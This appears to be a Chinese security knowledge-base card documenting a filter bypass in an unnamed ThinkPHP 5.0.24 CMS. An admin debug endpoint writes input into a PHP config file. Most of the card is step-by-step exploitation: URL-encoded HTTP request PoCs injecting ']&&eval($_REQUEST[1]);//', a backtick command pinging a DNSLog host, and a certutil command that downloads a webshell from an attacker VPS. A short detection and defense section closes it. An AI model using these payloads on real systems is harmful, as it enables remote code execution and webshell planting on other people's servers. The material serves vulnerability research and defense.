---
id: web-php-rce-tp5-cms-debug-config-write-return-expression-append-bypass
title: TP5 CMS 后台 debug 配置写入的 <>? 过滤绕过：闭合 return 数组后在 return 表达式里用 &&eval 或反引号执行
type: scenario
domain: web
path: web/php/rce
technique: tp5-cms-debug-config-write-return-expression-bypass
tags:
- php
- thinkphp
- cms
- rce
- config-injection
- file-write
- filter-bypass
- eval
- backtick
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V891
  verified_at: '2026-11-17T05:26:21+08:00'
  notes: 已对照原文与37张截图核对：debug() 源码（input('id')→preg_replace('/[?><?]/')→拼接写入 app/extra/debug.php）、id=123 写入 ['name'=>'123',]、'];phpinfo();//' 与 echo 因 return 终止不执行、数组内 eval/换行均失败、'.'拼接反引号触发 Array to string 但 DNSLog 15:31:43 收到、'&'拼接无报错 DNSLog 15:35:55 收到、certutil 下载 1.php 与 phpinfo 5.6.9、']&&eval($_REQUEST[1]);//' 写入并 debug.php?1=phpinfo() 成功，全部与卡片一致。CMS 名称与版本原文未给出，仅 TP5.0.24，未填 affected_versions 正确
url: /docs/web/php/rce/web-php-rce-tp5-cms-debug-config-write-return-expression-append-bypass/
draft: false
kb_aliases:
- debug.php 配置写入 RCE
- return 数组闭合注入
- '&&eval 绕过'
- 反引号命令执行绕过
- app/extra/debug.php getshell
- TP5 debug 功能 getshell
- 过滤 <>? 绕过
---

## 一句话结论

某基于 ThinkPHP 5.0.24 的 CMS 后台 `admin` 模块 `api.php` 的 `debug()` 把用户传入的 `id` 拼进 `<?php return ['name'=>'<值>',];` 并 `file_put_contents` 写回 `app/extra/debug.php`；过滤只 `preg_replace("/[?><?]/",'')` 去掉 `<` `>` `?`，单引号、中括号、反引号、`&`、`$` 均保留。虽然 `return` 之后的语句不会执行，但可以闭合数组 `']` 后在 **return 表达式内部**追加 `&&eval($_REQUEST[1])` 或 `&`反引号命令``，再用 `//` 注释掉原尾部，形成后台 getshell（原文实测 `']&&eval($_REQUEST[1]);//` 与 `']&`certutil ... 1.php`;//` 均成功）。

## 原理

- **写入逻辑**：`/app/admin/controller/api.php` 的 `debug()`：
  ```php
  $path = 'app/extra/debug.php';
  $file = include $path;
  $config = array('name' => input('id'));
  $config = preg_replace("/[?><?]/", '', $config);
  $res = array_merge($file, $config);
  $str = '<?php return [';
  foreach ($res as $key => $value) {
      $str .= '\'' . $key . '\'' . '=>' . '\'' . $value . '\'' . ',';
  }
  $str .= ']; ';
  file_put_contents($path, $str);
  ```
  `id` 的值被放进单引号字符串里，最终文件形如 `<?php return ['name'=>'<id>',];`。
- **过滤缺口**：`preg_replace("/[?><?]/", '')` 只移除 `<`、`>`、`?`，目的是阻止 `<?php`/`<?=` 标签；但**单引号、`]`、`[`、反引号、`&`、`$`、`(`、`)`、`;`、`/` 都不过滤**，足以闭合原数组并构造新的 PHP 表达式。
- **为什么 `'];phpinfo();//` 不执行**：`return` 是语言结构，脚本在 `return` 处结束，`return` 之后的 `phpinfo()`/`echo` 都不会执行——所以必须把恶意表达式放进 `return` 的表达式求值里。
- **`']&&eval($_REQUEST[1]);//` 为什么执行**：写入后文件为
  `<?php return ['name'=>'123']&&eval($_REQUEST[1]);//',];`
  `return` 计算表达式 `['name'=>'123'] && eval($_REQUEST[1])`；非空数组为真，`&&` 继续求值右侧 `eval($_REQUEST[1])`，随后 `//` 注释掉原尾部 `',];`。访问 `debug.php?1=phpinfo();` 即执行任意 PHP 代码。
- **反引号命令执行**：写入 `<?php return ['name'=>'123'].`ping ...`;//` 时，点号会把数组与命令结果做字符串拼接，命令仍被执行但页面报 `Array to string conversion`；把 `.` 换成 `&`（URL 中需编码为 `%26`）后为 `['name'=>'123'] & `ping ...``，命令表达式先求值（执行 ping），再参与按位运算，页面不再报错，DNSLog 收到请求，证明命令执行成功。
- **为什么能 getshell**：命令执行无回显，但可执行任意系统命令（过滤只限制 `<>?`，不阻止反引号与 `&`）。Windows 下用 `certutil -urlcache -split -f http://vps/shell 1.php` 下载一句话木马到 `app/extra/1.php`，访问即执行；也可直接 `']&&eval($_REQUEST[1]);//` 写代码执行。

## 触发条件

- 目标为 ThinkPHP 5.x 的该 CMS，后台 `admin-api-debug` 路由可访问（需要后台管理员会话）。
- `app/extra/debug.php` 存在且 Web 进程可写（文件不存在时 `include` 报错但仍会写入）。
- 过滤仅移除 `< > ?`；`eval`/反引号未被 `disable_functions` 禁用（`eval` 是语言结构无法禁用，反引号依赖 `shell_exec`）。
- 能访问 Web 根下 `app/extra/debug.php`（原文该路径可直接访问）。

## 利用步骤

1. 进入后台，访问 `/index.php/admin-api-debug.html?id=123`，确认返回 `{"code":1,"msg":"操作成功"}` 并写入 `app/extra/debug.php`：
   `<?php return ['name'=>'123',];`
2. 访问 `/app/extra/debug.php` 确认文件可执行（空白页即正常）。
3. 代码执行：提交 `id=123']&&eval($_REQUEST[1]);//`（URL 编码后为 `123%27%5D%26%26eval(%24_REQUEST%5B1%5D)%3B%2F%2F`），文件变为：
   `<?php return ['name'=>'123']&&eval($_REQUEST[1]);//',];`
4. 访问 `/app/extra/debug.php?1=phpinfo();`，页面输出 phpinfo，代码执行成功。
5. 无回显命令执行变体：提交 `id=123']&`ping xxx.dnslog.cn`;//`，访问 debug.php 后 DNSLog 收到记录（命令执行成功）。
6. 获取 shell（Windows）：在自己 VPS 放一句话木马 `shell`，提交
   `id=']&`certutil -urlcache -split -f http://vps:83/shell 1.php`;//`
   访问 debug.php 后 `app/extra/1.php` 被下载为 `<?php eval($_REQUEST[1]);?>`，访问 `1.php?1=phpinfo();` 验证。

## PoC

```http
GET /index.php/admin-api-debug.html?id=123%27%5D%26%26eval(%24_REQUEST%5B1%5D)%3B%2F%2F HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

写入结果：

```php
<?php return ['name'=>'123']&&eval($_REQUEST[1]);//',];
```

```http
GET /app/extra/debug.php?1=phpinfo(); HTTP/1.1
Host: target
```

无回显命令执行（DNSLog 验证）：

```http
GET /index.php/admin-api-debug.html?id=123%27%5D%26%60ping%20123.xxx.dnslog.cn%60%3B%2F%2F HTTP/1.1
Host: target
```

写入结果：

```php
<?php return ['name'=>'123']&`ping 123.xxx.dnslog.cn`;//',];
```

Windows 下载一句话：

```http
GET /index.php/admin-api-debug.html?id=%27%5D%26%60certutil%20-urlcache%20-split%20-f%20http%3A%2F%2Fvps%3A83%2Fshell%201.php%60%3B%2F%2F HTTP/1.1
Host: target
```

## 变体与关联

- 与库内 `web-php-rce-tuzicms-do-fenye-config-write-rce` 对比：同属「后台配置写入 PHP 源码注入」，但 TuziCMS 卡是闭合数组元素（`11', phpinfo(), //`）直接写入代码；本卡写入处外层是 `return [...]`，且过滤移除了 `<>?`，需要用 `&&eval`/反引号把副作用放进 return 表达式，属于不同的绕过路径。
- `return` 之后不能执行语句，是本题前两次尝试失败的原因；同类「return 数组写配置」的点都可套用「闭合数组 + `&&`/`&` + `//` 注释尾部」的思路。
- 若 `shell_exec` 被禁用，反引号变体失效，但仍可尝试 `&&eval` 代码执行（`eval` 是语言结构）；反之若 `eval` 在特殊加固环境受限，命令执行变体可作替代。

## 检测与防御

- 禁止把用户输入直接拼进 PHP 配置文件；配置写入使用 `var_export`/`json_encode` 并严格转义，或改用非 PHP 格式（JSON/INI）。
- 删除或鉴权后台 debug/调试类接口，生产环境关闭 debug 功能；`app/extra` 目录对 Web 进程只读并做完整性监控。
- 对 `id` 做白名单校验（只允许字母数字），拒绝引号、方括号、反引号、`&`、`$`、分号等字符。
- `disable_functions` 禁用 `shell_exec`/`exec`/`system` 等；WAF 关注 `id=` 中的 `%27%5D`（`']`）、`%26%26eval`、`%60`（反引号）等组合特征。
- 监控 `app/extra/*.php` 与 Web 根新增文件、异常 `file_put_contents` 写入与 debug.php 访问。
